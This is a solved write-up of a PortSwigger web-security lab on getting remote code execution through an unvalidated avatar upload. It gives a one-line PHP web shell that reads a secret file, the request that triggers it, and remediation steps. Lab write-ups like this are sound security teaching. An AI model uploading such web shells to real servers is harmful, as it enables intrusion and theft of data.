# Lab: Remote code execution via web shell upload

**Difficulty:** Apprentice  
**Topic:** File Upload Vulnerabilities / RCE  
**Status:** ✅ Solved  
**Lab:** `https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload`

## Goal
The image upload function performs no validation on uploaded files. Upload a basic PHP web shell and use it to exfiltrate the contents of `/home/carlos/secret`.

## Vulnerability
The application accepts arbitrary files and stores them in `/files/avatars/` — a directory served by the web server and configured to execute PHP. There is no validation of:
- file extension,
- content type,
- file contents.

Uploading a `.php` file results in server-side code execution when the file is requested.

## Exploit

1. **Log in as `wiener:peter`** and upload any image as an avatar. Open the account page and note that the avatar is fetched from:

   ```
   GET /files/avatars/<your-image>
   ```

2. **Create a web shell.** File `exploit.php`:

   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```

   This reads the secret file and returns its contents in the response.

3. **Upload `exploit.php`** via the avatar upload form. The response confirms the upload succeeded.

4. **Request the uploaded file** in Burp Repeater:

   ```
   GET /files/avatars/exploit.php HTTP/1.1
   ```

   The server executes the PHP script and returns Carlos's secret in the response body.

5. **Submit the secret** using the button in the lab banner.

## Why it worked
- The upload function accepts any file type.
- Uploaded files are stored in a web-accessible directory.
- The server executes PHP files in that directory.
- Requesting the uploaded `.php` file triggers code execution on the server.

## Fix
- **Whitelist** allowed extensions (`.jpg`, `.png`, `.gif`) and validate content type and magic bytes.
- Store uploaded files **outside the webroot**, or in a directory where execution is disabled.
- Rename uploaded files to random names with a safe extension.
- Serve uploads through a separate domain or static file server without script execution.
- Disable PHP execution in the upload directory (`php_flag engine off` in Apache).

## Takeaway
Unrestricted file upload plus server-side execution equals remote code execution. A single `.php` file turns the server into a shell — and if the upload directory is web-accessible, the path to RCE is one request away.
